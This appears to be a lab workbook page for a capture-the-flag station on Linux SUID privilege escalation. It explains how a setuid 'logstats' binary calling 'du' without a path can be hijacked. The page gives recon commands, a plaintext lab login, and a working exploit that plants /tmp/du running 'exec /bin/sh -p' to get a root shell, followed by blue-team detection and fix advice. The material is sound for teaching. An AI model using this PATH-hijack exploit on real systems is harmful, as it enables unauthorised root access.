# C04 · Station A — SUID trigger · ★★☆☆

> **Chapter:** [[Chapter-04-Overview]] · **Next:** [[C04-Station-B-Cron-PATH]]
> **Play it on:** `hollow-fileproc-01` (`target-suid`), not on the PATH host
> **Full walkthrough:** [[C01-Station-C-PATH-Hijack]]
> **In one line:** setuid `logstats` calls `du` with no slash. Your `du`, placed first on `PATH`, runs as root.

This station is already planted in Chapter 01. The page there is the long version. This page is the same bug, named as the first PATH trigger.

---

## 1. Mission brief

`/usr/local/bin/logstats` is setuid root and asks the shell to run `du`. You do not edit the binary. You give the shell a `du` of your own and make sure that name is found first.

## 2. Recon

```bash
ssh labuser1@target-suid    # password: password123
find / -perm -u=s -type f 2>/dev/null
strings /usr/local/bin/logstats | grep du
```

The binary is `-rwsr-xr-x` and owned by root. `strings` shows `du` with no `/usr/bin` in front of it.

## 3. The flaw

A setuid program that calls a short name inherits the caller's `PATH` for that lookup. First match wins, and the match runs with the setuid effective uid.

## 4. The exploit — see it first

```mermaid
flowchart LR
    A["<b>logstats</b><br/>setuid root<br/>calls du"] --> B["<b>Your /tmp/du</b><br/>first on PATH"]
    B --> C["<b>uid=0</b><br/>/bin/sh -p"]
    classDef attack fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    classDef root fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
    class A,B attack
    class C root
```

```bash
echo '#!/bin/sh' > /tmp/du
echo 'exec /bin/sh -p' >> /tmp/du
chmod +x /tmp/du
PATH=/tmp:$PATH /usr/local/bin/logstats
id
cat /root/flag.txt
```

`-p` is required. A setuid shell drops the extra uid without it.

## 5. Why it works

The kernel runs `logstats` as root because of the setuid bit. The program then asks `/bin/sh` to run the word `du`. The shell searches `$PATH`. `/tmp` is first, so `/tmp/du` runs as root.

## 6. Pitfalls

- Forgetting `chmod +x` means the shell skips your file and runs `/usr/bin/du`.
- Forgetting `-p` gives a shell that looks like yours, not root.
- `PATH=/tmp:$PATH` applies to that one command. Your later prompt is unchanged.

## 7. Blue team: detect

```bash
find / -perm -u=s -type f -exec strings {} \; 2>/dev/null | grep -E '^[a-z]+$'
```

A setuid binary whose strings include a short command name is the finding.

## 8. Blue team: fix

Call `/usr/bin/du` inside the program. Drop the setuid bit if the tool does not need it.

## 9. What you learned

A short name inside a privileged program is a search you can win. The next station is the same search on a timer: [[C04-Station-B-Cron-PATH]].
